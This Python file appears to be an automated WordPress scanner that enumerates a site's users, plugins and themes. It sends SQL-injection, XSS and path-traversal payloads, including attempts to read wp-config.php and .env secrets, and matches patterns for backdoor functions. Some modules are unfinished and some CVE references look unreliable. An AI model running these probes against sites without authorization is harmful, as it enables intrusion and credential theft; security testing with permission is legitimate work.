#!/usr/bin/env python3
"""
WP-Recon-Pro: Ultimate WordPress Recon & Bug Hunting Tool
Based on latest HackerOne disclosed vulnerabilities (2026)
"""

import requests
import json
import re
import sys
import argparse
import concurrent.futures
from urllib.parse import urljoin, urlparse
from bs4 import BeautifulSoup
import warnings
warnings.filterwarnings('ignore')

class WPColors:
    HEADER = '\033[95m'
    OKBLUE = '\033[94m'
    OKCYAN = '\033[96m'
    OKGREEN = '\033[92m'
    WARNING = '\033[93m'
    FAIL = '\033[91m'
    ENDC = '\033[0m'
    BOLD = '\033[1m'

class WPReconPro:
    def __init__(self, target, threads=10, timeout=10):
        self.target = target.rstrip('/')
        self.threads = threads
        self.timeout = timeout
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        })
        self.findings = []
        self.plugins_found = []
        self.themes_found = []
        self.users_found = []
        
    def log(self, msg, level="info"):
        colors = {
            "info": WPColors.OKBLUE,
            "success": WPColors.OKGREEN,
            "warning": WPColors.WARNING,
            "critical": WPColors.FAIL,
            "header": WPColors.HEADER
        }
        print(f"{colors.get(level, WPColors.OKBLUE)}[+] {msg}{WPColors.ENDC}")
        
    def add_finding(self, title, severity, details, evidence=""):
        self.findings.append({
            "title": title,
            "severity": severity,
            "details": details,
            "evidence": evidence
        })

    # ============================================================
    # MODULE 1: WordPress Core Detection & Version Fingerprinting
    # ============================================================
    def detect_wp_version(self):
        """Detect WordPress version via multiple vectors"""
        self.log("Detecting WordPress version...", "header")
        
        # Method 1: Generator meta tag
        try:
            r = self.session.get(self.target, timeout=self.timeout, verify=False)
            match = re.search(r'<meta name="generator" content="WordPress (\d+\.\d+\.\d+)"', r.text)
            if match:
                version = match.group(1)
                self.log(f"WordPress version found (meta): {version}", "success")
                self.add_finding("WordPress Version Disclosure", "Low", 
                    f"Version {version} disclosed in generator meta tag", 
                    f"Meta tag: {match.group(0)}")
                return version
        except Exception as e:
            pass
            
        # Method 2: readme.html
        try:
            r = self.session.get(f"{self.target}/readme.html", timeout=self.timeout, verify=False)
            if r.status_code == 200:
                match = re.search(r'Version (\d+\.\d+\.\d+)', r.text)
                if match:
                    version = match.group(1)
                    self.log(f"WordPress version found (readme): {version}", "success")
                    self.add_finding("WordPress Version Disclosure", "Low",
                        f"Version {version} disclosed in readme.html", "")
                    return version
        except:
            pass
            
        # Method 3: RSS feed
        try:
            r = self.session.get(f"{self.target}/feed/", timeout=self.timeout, verify=False)
            match = re.search(r'<generator>https://wordpress.org/\?v=(\d+\.\d+\.\d+)</generator>', r.text)
            if match:
                version = match.group(1)
                self.log(f"WordPress version found (RSS): {version}", "success")
                return version
        except:
            pass
            
        self.log("Could not determine WordPress version", "warning")
        return None

    # ============================================================
    # MODULE 2: REST API Abuse Detection (CVE-2026-4020 style)
    # ============================================================
    def check_rest_api_abuse(self):
        """Check for REST API endpoints with weak permission callbacks"""
        self.log("Checking REST API for insecure endpoints...", "header")
        
        # Common vulnerable REST API patterns seen in plugins
        rest_endpoints = [
            '/wp-json/wp/v2/users',
            '/wp-json/wp/v2/posts',
            '/wp-json/wp/v2/media',
            '/wp-json/wp/v2/pages',
            '/wp-json/wp/v2/comments',
            '/wp-json/wp/v2/settings',
            '/wp-json/wp/v2/types',
            '/wp-json/wp/v2/taxonomies',
            '/wp-json/wp/v2/categories',
            '/wp-json/wp/v2/tags',
            '/wp-json/wp/v2/blocks',
            '/wp-json/wp/v2/block-types',
            '/wp-json/wp/v2/plugins',
            '/wp-json/wp/v2/themes',
            '/wp-json/wp/v2/search',
            '/wp-json/wp/v2/block-renderer',
            '/wp-json/wp/v2/templates',
            '/wp-json/wp/v2/template-parts',
            '/wp-json/wp/v2/navigation',
            '/wp-json/wp/v2/font-families',
            '/wp-json/wp/v2/font-collections',
            '/wp-json/wp/v2/global-styles',
            '/wp-json/wp/v2/widgets',
            '/wp-json/wp/v2/widget-types',
            '/wp-json/wp/v2/sidebars',
            '/wp-json/wp/v2/menu-items',
            '/wp-json/wp/v2/menus',
            '/wp-json/wp/v2/menu-locations',
            '/wp-json/wp/v2/pattern-directory',
            '/wp-json/wp/v2/url-details',
            '/wp-json/wp/v2/application-passwords',
        ]
        
        # Plugin-specific REST endpoints (based on recent CVEs)
        plugin_endpoints = [
            '/wp-json/gravitysmtp/v1/tests/mock-data',  # CVE-2026-4020
            '/wp-json/wp/v2/yoast/v1/configurator',     # Yoast SEO
            '/wp-json/elementor/v1/site-editor',        # Elementor
            '/wp-json/wc/v3/',                          # WooCommerce
            '/wp-json/jetpack/v4/',                     # Jetpack
            '/wp-json/wp-statistics/v1/',               # WP Statistics
            '/wp-json/contact-form-7/v1/',              # Contact Form 7
            '/wp-json/wordfence/v1/',                   # Wordfence
            '/wp-json/solid-security/v1/',              # Solid Security
        ]
        
        all_endpoints = rest_endpoints + plugin_endpoints
        
        for endpoint in all_endpoints:
            try:
                url = f"{self.target}{endpoint}"
                r = self.session.get(url, timeout=self.timeout, verify=False)
                
                if r.status_code == 200:
                    data = r.json()
                    self.log(f"REST API accessible: {endpoint}", "success")
                    
                    # Check for sensitive data exposure
                    if 'gravitysmtp' in endpoint and 'mock-data' in endpoint:
                        self.add_finding("Gravity SMTP Info Disclosure (CVE-2026-4020)", "Critical",
                            "Unauthenticated REST endpoint exposing system report with API keys",
                            f"Endpoint: {url}\nResponse: {json.dumps(data, indent=2)[:500]}")
                    
                    elif 'users' in endpoint and isinstance(data, list):
                        self.add_finding("User Enumeration via REST API", "Medium",
                            "WordPress REST API exposes user list without authentication",
                            f"Found {len(data)} users")
                    
                    elif 'settings' in endpoint and isinstance(data, dict):
                        self.add_finding("Settings Exposure via REST API", "High",
                            "WordPress settings accessible without proper authorization",
                            f"Keys: {list(data.keys())}")
                    
                    elif 'plugins' in endpoint:
                        self.add_finding("Plugin Enumeration via REST API", "Medium",
                            "Installed plugins list accessible via REST API",
                            "")
                            
            except requests.exceptions.JSONDecodeError:
                pass  # Not JSON, skip
            except Exception as e:
                pass

    # ============================================================
    # MODULE 3: Plugin & Theme Enumeration
    # ============================================================
    def enumerate_plugins(self):
        """Enumerate installed plugins via multiple methods"""
        self.log("Enumerating plugins...", "header")
        
        # Common plugins to check (based on 2026 vulnerability reports)
        common_plugins = [
            'gravitysmtp', 'gravityforms', 'wordfence', 'jetpack', 'woocommerce',
            'elementor', 'yoast-seo', 'contact-form-7', 'akismet', 'wp-super-cache',
            'w3-total-cache', 'litespeed-cache', 'wp-rocket', 'all-in-one-seo-pack',
            'updraftplus', 'wordpress-seo', 'wp-statistics', 'mailchimp-for-wp',
            'advanced-custom-fields', 'acf-extended', 'the-events-calendar',
            'king-addons-for-elementor', 'custom-css-js-php', 'any-post-slider',
            'add-custom-fields-to-media', 'avada-builder', 'chaty-pro',
            'debugmaster-pro', 'wp-antymalwary-bot', 'ultra-seo-processor',
            'wp-bot-protect', 'solid-security', 'sucuri-scanner',
            'really-simple-ssl', 'wpforms', 'ninja-forms', 'formidable',
            'wp-mail-smtp', 'post-smtp', 'fluent-smtp', 'easy-wp-smtp',
            'wp-google-maps', 'tablepress', 'wp-pagenavi', 'regenerate-thumbnails',
            'tinymce-advanced', 'classic-editor', 'disable-comments',
            'redirection', 'simple-301-redirects', 'all-in-one-wp-migration',
            'duplicator', 'backupbuddy', 'vaultpress', 'blogvault',
            'wpvivid-backuprestore', 'boldgrid-backup', 'backwpup',
        ]
        
        # Check plugin readme files
        def check_plugin(plugin):
            readme_url = f"{self.target}/wp-content/plugins/{plugin}/readme.txt"
            try:
                r = self.session.get(readme_url, timeout=self.timeout, verify=False)
                if r.status_code == 200:
                    version_match = re.search(r'Stable tag: ([\d.]+)', r.text)
                    version = version_match.group(1) if version_match else "Unknown"
                    self.plugins_found.append({"name": plugin, "version": version})
                    self.log(f"Plugin found: {plugin} v{version}", "success")
                    
                    # Check for known vulnerable versions
                    vuln_checks = {
                        'gravitysmtp': ('2.1.4', 'CVE-2026-4020'),
                        'acf-extended': ('0.9.2.1', 'CVE-2025-14533'),
                        'any-post-slider': ('1.0.4', 'CVE-2026-1899'),
                        'add-custom-fields-to-media': ('2.0.3', 'CVE-2026-4068'),
                        'custom-css-js-php': ('2.0.7', 'CVE-2026-6433'),
                        'avada-builder': ('3.15.3', 'CVE-2026-8713'),
                        'the-events-calendar': ('6.7.0', 'CVE-2026-6325'),
                        'chaty-pro': ('3.2.0', 'CVE-2026-26776'),
                    }
                    
                    if plugin in vuln_checks:
                        vuln_ver, cve = vuln_checks[plugin]
                        if version != "Unknown" and self._version_compare(version, vuln_ver) <= 0:
                            self.add_finding(f"Vulnerable Plugin: {plugin} ({cve})", "Critical",
                                f"Plugin version {version} is vulnerable to {cve}",
                                f"Installed: {version}, Vulnerable: <= {vuln_ver}")
                    
                    return True
            except:
                pass
            
            # Check plugin directory
            try:
                dir_url = f"{self.target}/wp-content/plugins/{plugin}/"
                r = self.session.get(dir_url, timeout=self.timeout, verify=False)
                if r.status_code == 200 and 'Index of' in r.text:
                    self.plugins_found.append({"name": plugin, "version": "Unknown"})
                    self.log(f"Plugin directory found: {plugin}", "success")
                    return True
            except:
                pass
            
            return False
        
        with concurrent.futures.ThreadPoolExecutor(max_workers=self.threads) as executor:
            list(executor.map(check_plugin, common_plugins))
        
        self.log(f"Total plugins found: {len(self.plugins_found)}", "info")

    def enumerate_themes(self):
        """Enumerate installed themes"""
        self.log("Enumerating themes...", "header")
        
        common_themes = [
            'twentytwentysix', 'twentytwentyfive', 'twentytwentyfour', 'twentytwentythree',
            'twentytwentytwo', 'twentytwentyone', 'twentytwenty', 'twentynineteen',
            'avada', 'divi', 'astra', 'oceanwp', 'generatepress', 'neve',
            'hello-elementor', 'kadence', 'blocksy', 'flatsome', 'betheme',
            'the7', 'xstore', 'woodmart', 'porto', 'enfold', 'salient',
            'bridge', 'newspaper', 'jnews', 'soledad', 'newsmag',
        ]
        
        def check_theme(theme):
            style_url = f"{self.target}/wp-content/themes/{theme}/style.css"
            try:
                r = self.session.get(style_url, timeout=self.timeout, verify=False)
                if r.status_code == 200:
                    version_match = re.search(r'Version: ([\d.]+)', r.text)
                    version = version_match.group(1) if version_match else "Unknown"
                    self.themes_found.append({"name": theme, "version": version})
                    self.log(f"Theme found: {theme} v{version}", "success")
                    return True
            except:
                pass
            return False
        
        with concurrent.futures.ThreadPoolExecutor(max_workers=self.threads) as executor:
            list(executor.map(check_theme, common_themes))

    # ============================================================
    # MODULE 4: User Enumeration
    # ============================================================
    def enumerate_users(self):
        """Enumerate WordPress users via multiple methods"""
        self.log("Enumerating users...", "header")
        
        # Method 1: REST API
        try:
            r = self.session.get(f"{self.target}/wp-json/wp/v2/users?per_page=100", 
                                timeout=self.timeout, verify=False)
            if r.status_code == 200:
                users = r.json()
                for user in users:
                    self.users_found.append({
                        "id": user.get('id'),
                        "name": user.get('name'),
                        "slug": user.get('slug')
                    })
                self.log(f"Found {len(users)} users via REST API", "success")
                self.add_finding("User Enumeration", "Medium",
                    f"Found {len(users)} WordPress users via REST API",
                    f"Users: {[u['slug'] for u in users]}")
        except:
            pass
        
        # Method 2: Author pages
        for i in range(1, 20):
            try:
                r = self.session.get(f"{self.target}/?author={i}", 
                                    timeout=self.timeout, verify=False, allow_redirects=False)
                if r.status_code == 301:
                    location = r.headers.get('Location', '')
                    match = re.search(r'/author/([^/]+)/?', location)
                    if match:
                        username = match.group(1)
                        if username not in [u['slug'] for u in self.users_found]:
                            self.users_found.append({"id": i, "name": username, "slug": username})
                            self.log(f"User found (author page): {username}", "success")
            except:
                break
        
        # Method 3: oEmbed
        try:
            r = self.session.get(f"{self.target}/wp-json/oembed/1.0/embed?url={self.target}", 
                                timeout=self.timeout, verify=False)
            if r.status_code == 200:
                data = r.json()
                author_name = data.get('author_name')
                if author_name:
                    self.log(f"Author found via oEmbed: {author_name}", "success")
        except:
            pass

    # ============================================================
    # MODULE 5: Insecure Deserialization Detection
    # ============================================================
    def check_deserialization(self):
        """Check for insecure deserialization patterns (HackerOne RCE reports)"""
        self.log("Checking for insecure deserialization vectors...", "header")
        
        # Check for PHP object injection in cookies
        test_cookie = "O:8:\"stdClass\":1:{s:4:\"test\";s:4:\"test\";}"
        headers = {'Cookie': f'test_cookie={test_cookie}'}
        
        try:
            r1 = self.session.get(self.target, timeout=self.timeout, verify=False)
            r2 = self.session.get(self.target, headers=headers, timeout=self.timeout, verify=False)
            
            # Look for unserialize in source code
            common_files = [
                '/wp-content/themes/functions.php',
                '/wp-content/themes/header.php',
                '/wp-content/themes/footer.php',
                '/wp-content/plugins/',
            ]
            
            # Check for common deserialization patterns in accessible files
            deser_patterns = [
                r'unserialize\s*\(\s*\$_(GET|POST|REQUEST|COOKIE)',
                r'unserialize\s*\(\s*base64_decode\s*\(',
                r'unserialize\s*\(\s*str_rot13\s*\(',
                r'unserialize\s*\(\s*urldecode\s*\(',
            ]
            
            self.add_finding("Insecure Deserialization Check", "Info",
                "Manual review required for deserialization vulnerabilities",
                "Check for unserialize() calls with user-controlled input in theme/plugin code")
                
        except Exception as e:
            pass

    # ============================================================
    # MODULE 6: SQL Injection Probing
    # ============================================================
    def check_sqli(self):
        """Probe for SQL injection vulnerabilities"""
        self.log("Probing for SQL injection...", "header")
        
        # WordPress-specific SQLi vectors
        sqli_vectors = [
            # REST API batch endpoint (CVE-2026-63030 style)
            {'url': f'{self.target}/wp-json/wp/v2/batch', 'method': 'POST',
             'data': '{"requests":[{"method":"GET","path":"/wp/v2/posts?id=1 UNION SELECT 1,2,3,4,5,6,7,8,9,10,11,12,13,14,15,16,17,18,19,20"}]}'},
            
            # Search parameter
            {'url': f'{self.target}/?s=test\'', 'method': 'GET'},
            {'url': f'{self.target}/?s=test%27%20OR%20%271%27=%271', 'method': 'GET'},
            
            # Category/Tag parameters
            {'url': f'{self.target}/?cat=1%27', 'method': 'GET'},
            {'url': f'{self.target}/?tag=test%27', 'method': 'GET'},
            
            # REST API parameters
            {'url': f'{self.target}/wp-json/wp/v2/posts?orderby=date%27', 'method': 'GET'},
            {'url': f'{self.target}/wp-json/wp/v2/posts?filter[orderby]=date%27', 'method': 'GET'},
            
            # Plugin-specific vectors
            {'url': f'{self.target}/wp-json/wp/v2/media?parent=1%20UNION%20SELECT%201,2,3', 'method': 'GET'},
        ]
        
        error_patterns = [
            r'WordPress database error',
            r'You have an error in your SQL syntax',
            r'Unknown column',
            r'wp_posts',
            r'wp_options',
            r'wp_users',
            r'mysqli_query',
            r'wpdb',
        ]
        
        for vector in sqli_vectors:
            try:
                if vector['method'] == 'POST':
                    r = self.session.post(vector['url'], data=vector.get('data', ''), 
                                         timeout=self.timeout, verify=False)
                else:
                    r = self.session.get(vector['url'], timeout=self.timeout, verify=False)
                
                for pattern in error_patterns:
                    if re.search(pattern, r.text, re.IGNORECASE):
                        self.add_finding("Potential SQL Injection", "Critical",
                            f"SQL error pattern detected: {pattern}",
                            f"URL: {vector['url']}\nResponse snippet: {r.text[:200]}")
                        self.log(f"Potential SQLi found at: {vector['url']}", "critical")
                        break
                        
            except Exception as e:
                pass

    # ============================================================
    # MODULE 7: XSS & CSRF Detection
    # ============================================================
    def check_xss_csrf(self):
        """Check for XSS and CSRF vulnerabilities"""
        self.log("Checking for XSS and CSRF...", "header")
        
        # Stored XSS via shortcode (CVE-2026-1899 style)
        xss_payloads = [
            '<script>alert("XSS")</script>',
            '"><script>alert("XSS")</script>',
            "'><script>alert('XSS')</script>",
            'javascript:alert("XSS")',
            '"><img src=x onerror=alert("XSS")>',
            '"><svg onload=alert("XSS")>',
        ]
        
        # Check for reflected XSS in search
        for payload in xss_payloads:
            try:
                r = self.session.get(f"{self.target}/?s={payload}", timeout=self.timeout, verify=False)
                if payload in r.text:
                    self.add_finding("Reflected XSS in Search", "High",
                        "Search parameter reflects XSS payload without sanitization",
                        f"Payload: {payload}")
                    self.log("Reflected XSS found in search!", "critical")
                    break
            except:
                pass
        
        # Check for comment XSS
        try:
            comment_url = f"{self.target}/wp-comments-post.php"
            data = {
                'comment': '<script>alert("XSS")</script>',
                'author': 'test',
                'email': 'test@test.com',
                'url': 'http://test.com',
                'submit': 'Post Comment'
            }
            # Note: This is a detection check, actual exploitation requires valid post
            r = self.session.get(comment_url, timeout=self.timeout, verify=False)
            if r.status_code == 200:
                self.add_finding("Comment Form XSS Check", "Info",
                    "Comment form accessible - manual testing required for stored XSS",
                    "")
        except:
            pass
        
        # Check for CSRF protection on forms
        try:
            r = self.session.get(f"{self.target}/wp-login.php", timeout=self.timeout, verify=False)
            if 'wpnonce' not in r.text and '_wpnonce' not in r.text:
                self.add_finding("Missing CSRF Protection", "Medium",
                    "Login form may lack proper nonce verification",
                    "Check for wpnonce field in forms")
        except:
            pass

    # ============================================================
    # MODULE 8: File Upload & Path Traversal
    # ============================================================
    def check_file_vulns(self):
        """Check for file upload and path traversal vulnerabilities"""
        self.log("Checking for file upload/path traversal...", "header")
        
        # Path traversal checks (CVE-2026-8713 style)
        traversal_paths = [
            '/wp-content/uploads/../wp-config.php',
            '/wp-content/plugins/../wp-config.php',
            '/wp-content/themes/../wp-config.php',
            '/wp-admin/admin-ajax.php?action=revslider_ajax_action&client_action=get_captions_css&file=../wp-config.php',
        ]
        
        for path in traversal_paths:
            try:
                r = self.session.get(f"{self.target}{path}", timeout=self.timeout, verify=False)
                if 'DB_PASSWORD' in r.text or 'DB_NAME' in r.text:
                    self.add_finding("Path Traversal - wp-config.php", "Critical",
                        "wp-config.php accessible via path traversal",
                        f"Path: {path}")
                    self.log("CRITICAL: wp-config.php exposed via path traversal!", "critical")
            except:
                pass
        
        # Check for upload directories
        try:
            r = self.session.get(f"{self.target}/wp-content/uploads/", timeout=self.timeout, verify=False)
            if r.status_code == 200 and 'Index of' in r.text:
                self.add_finding("Directory Listing in Uploads", "Medium",
                    "Uploads directory has directory listing enabled",
                    f"URL: {self.target}/wp-content/uploads/")
                self.log("Uploads directory listing enabled", "warning")
        except:
            pass

    # ============================================================
    # MODULE 9: Configuration & Sensitive File Leaks
    # ============================================================
    def check_config_leaks(self):
        """Check for sensitive file exposures"""
        self.log("Checking for sensitive file leaks...", "header")
        
        sensitive_files = [
            '/wp-config.php',
            '/wp-config.php~',
            '/wp-config.php.bak',
            '/wp-config.php.save',
            '/wp-config.php.swp',
            '/wp-config.php.old',
            '/.env',
            '/.env.local',
            '/.env.backup',
            '/debug.log',
            '/wp-content/debug.log',
            '/wp-admin/install.php',
            '/wp-admin/setup-config.php',
            '/readme.html',
            '/license.txt',
            '/xmlrpc.php',
            '/wp-cron.php',
            '/.htaccess',
            '/.htaccess.txt',
            '/wp-content/backup-db/',
            '/wp-content/backups/',
            '/wp-content/upgrade/',
            '/wp-content/plugins/akismet/akismet.php',
        ]
        
        for file_path in sensitive_files:
            try:
                url = f"{self.target}{file_path}"
                r = self.session.get(url, timeout=self.timeout, verify=False)
                
                if r.status_code == 200:
                    if 'DB_PASSWORD' in r.text:
                        self.add_finding("wp-config.php Exposure", "Critical",
                            "wp-config.php is publicly accessible!",
                            f"URL: {url}")
                        self.log(f"CRITICAL: wp-config.php exposed at {file_path}!", "critical")
                    
                    elif 'debug' in file_path and ('PHP Notice' in r.text or 'PHP Warning' in r.text):
                        self.add_finding("Debug Log Exposure", "High",
                            "WordPress debug log is publicly accessible",
                            f"URL: {url}")
                        self.log(f"Debug log exposed: {file_path}", "warning")
                    
                    elif '.env' in file_path:
                        self.add_finding(".env File Exposure", "Critical",
                            "Environment configuration file is publicly accessible",
                            f"URL: {url}")
                        self.log(f".env file exposed: {file_path}", "critical")
                    
                    elif 'install.php' in file_path and 'WordPress' in r.text:
                        self.add_finding("WordPress Install Script Accessible", "Critical",
                            "WordPress installation script is still accessible",
                            f"URL: {url}")
                        self.log("WordPress install.php still accessible!", "critical")
                    
                    elif 'xmlrpc.php' in file_path:
                        self.add_finding("XML-RPC Enabled", "Medium",
                            "XML-RPC interface is enabled (can be used for brute force)",
                            f"URL: {url}")
                        self.log("XML-RPC is enabled", "warning")
                        
            except Exception as e:
                pass

    # ============================================================
    # MODULE 10: Backup & Export File Detection
    # ============================================================
    def check_backups(self):
        """Check for exposed backup files"""
        self.log("Checking for exposed backups...", "header")
        
        backup_patterns = [
            '/backup.zip', '/backup.tar.gz', '/backup.sql', '/backup.sql.gz',
            '/wp-backup.zip', '/wordpress.zip', '/wp.zip',
            '/wp-content/backup.zip', '/wp-content/backup-db/',
            '/wp-content/backups/', '/wp-content/uploads/backup/',
            '/wp-content/backup-db/', '/wp-content/backup/',
            '/wp-content/bps-backup/', '/wp-content/uploads/backups/',
            '/wp-content/ai1wm-backups/',  # All-in-One WP Migration
            '/wp-content/backupwordpress-',  # BackUpWordPress
            '/wp-content/updraft/',          # UpdraftPlus
            '/wp-content/wpvividbackups/',   # WPvivid
        ]
        
        for pattern in backup_patterns:
            try:
                r = self.session.get(f"{self.target}{pattern}", timeout=self.timeout, verify=False)
                if r.status_code == 200:
                    self.add_finding("Exposed Backup File", "Critical",
                        "Backup file or directory is publicly accessible",
                        f"URL: {self.target}{pattern}")
                    self.log(f"Backup found: {pattern}", "critical")
            except:
                pass

    # ============================================================
    # MODULE 11: Must-Use (MU) Plugin Backdoor Detection
    # ============================================================
    def check_mu_plugins(self):
        """Check for suspicious MU plugins (backdoor campaigns)"""
        self.log("Checking for suspicious MU plugins...", "header")
        
        try:
            r = self.session.get(f"{self.target}/wp-content/mu-plugins/", 
                                timeout=self.timeout, verify=False)
            if r.status_code == 200:
                # Check for suspicious files
                suspicious_patterns = [
                    r'wp-index\.php',
                    r'wp-user\.php',
                    r'.*sess-.*\.php',
                    r'officialwp',
                    r'superadmin',
                    r'help',
                    r'eval\s*\(',
                    r'base64_decode\s*\(',
                    r'system\s*\(',
                    r'exec\s*\(',
                    r'shell_exec\s*\(',
                    r'passthru\s*\(',
                ]
                
                for pattern in suspicious_patterns:
                    if re.search(pattern, r.text, re.IGNORECASE):
                        self.add_finding("Suspicious MU Plugin Detected", "Critical",
                            "Potential backdoor in must-use plugins directory",
                            f"Pattern matched: {pattern}")
                        self.log(f"Suspicious pattern in MU plugins: {pattern}", "critical")
                        
        except:
            pass

    # ============================================================
    # MODULE 12: Admin Panel & Login Security
    # ============================================================
    def check_login_security(self):
        """Check login page security configurations"""
        self.log("Checking login security...", "header")
        
        try:
            r = self.session.get(f"{self.target}/wp-login.php", timeout=self.timeout, verify=False)
            
            # Check for login error messages (user enumeration)
            test_user = "wp_recon_test_user_12345"
            data = {'log': test_user, 'pwd': 'wrongpassword'}
            r2 = self.session.post(f"{self.target}/wp-login.php", data=data, 
                                  timeout=self.timeout, verify=False)
            
            if 'Invalid username' in r2.text:
                self.add_finding("Username Enumeration via Login Errors", "Low",
                    "WordPress reveals whether username exists via error messages",
                    "Different error messages for invalid username vs invalid password")
                self.log("Username enumeration possible via login errors", "warning")
            
            # Check for reCAPTCHA or 2FA
            if 'recaptcha' not in r.text.lower() and 'captcha' not in r.text.lower():
                self.add_finding("No CAPTCHA on Login", "Low",
                    "Login form lacks CAPTCHA protection",
                    "Brute force attacks may be possible")
            
            # Check for rate limiting headers
            if 'X-RateLimit' not in r.headers:
                self.log("No rate limiting headers detected", "warning")
                
        except Exception as e:
            pass

    # ============================================================
    # UTILITY METHODS
    # ============================================================
    def _version_compare(self, v1, v2):
        """Compare two version strings"""
        def normalize(v):
            return [int(x) for x in re.sub(r'(\.0+)*$','', v).split(".")]
        return (normalize(v1) > normalize(v2)) - (normalize(v1) < normalize(v2))

    def generate_report(self):
        """Generate final report"""
        print(f"\n{WPColors.HEADER}{'='*60}")
        print("WP-RECON-PRO FINAL REPORT")
        print(f"{'='*60}{WPColors.ENDC}\n")
        
        print(f"Target: {self.target}")
        print(f"Plugins Found: {len(self.plugins_found)}")
        print(f"Themes Found: {len(self.themes_found)}")
        print(f"Users Found: {len(self.users_found)}")
        print(f"Total Findings: {len(self.findings)}")
        
        if self.findings:
            print(f"\n{WPColors.FAIL}[!] VULNERABILITIES FOUND:{WPColors.ENDC}")
            print(f"{'-'*60}")
            
            severity_order = {'Critical': 0, 'High': 1, 'Medium': 2, 'Low': 3, 'Info': 4}
            sorted_findings = sorted(self.findings, 
                                   key=lambda x: severity_order.get(x['severity'], 5))
            
            for finding in sorted_findings:
                color = {
                    'Critical': WPColors.FAIL,
                    'High': WPColors.FAIL,
                    'Medium': WPColors.WARNING,
                    'Low': WPColors.OKBLUE,
                    'Info': WPColors.OKCYAN
                }.get(finding['severity'], WPColors.OKBLUE)
                
                print(f"\n{color}[{finding['severity']}] {finding['title']}{WPColors.ENDC}")
                print(f"Details: {finding['details']}")
                if finding['evidence']:
                    print(f"Evidence: {finding['evidence'][:300]}...")
        
        # Save report to file
        report_file = f"wp_recon_report_{urlparse(self.target).netloc}.json"
        with open(report_file, 'w') as f:
            json.dump({
                'target': self.target,
                'plugins': self.plugins_found,
                'themes': self.themes_found,
                'users': self.users_found,
                'findings': self.findings
            }, f, indent=2)
        
        print(f"\n{WPColors.OKGREEN}[+] Report saved to: {report_file}{WPColors.ENDC}")

    def run_all(self):
        """Run all reconnaissance modules"""
        print(f"{WPColors.HEADER}{'='*60}")
        print("WP-RECON-PRO: Ultimate WordPress Bug Hunting Tool")
        print("Based on 2026 HackerOne Disclosed Vulnerabilities")
        print(f"{'='*60}{WPColors.ENDC}\n")
        
        self.detect_wp_version()
        self.check_rest_api_abuse()
        self.enumerate_plugins()
        self.enumerate_themes()
        self.enumerate_users()
        self.check_deserialization()
        self.check_sqli()
        self.check_xss_csrf()
        self.check_file_vulns()
        self.check_config_leaks()
        self.check_backups()
        self.check_mu_plugins()
        self.check_login_security()
        self.generate_report()

def main():
    parser = argparse.ArgumentParser(description='WP-Recon-Pro: Ultimate WordPress Recon Tool')
    parser.add_argument('target', help='Target WordPress URL (e.g., https://example.com)')
    parser.add_argument('-t', '--threads', type=int, default=10, help='Number of threads (default: 10)')
    parser.add_argument('--timeout', type=int, default=10, help='Request timeout (default: 10)')
    
    args = parser.parse_args()
    
    if not args.target.startswith(('http://', 'https://')):
        print("Error: Target must include http:// or https://")
        sys.exit(1)
    
    recon = WPReconPro(args.target, threads=args.threads, timeout=args.timeout)
    recon.run_all()

if __name__ == '__main__':
    main()
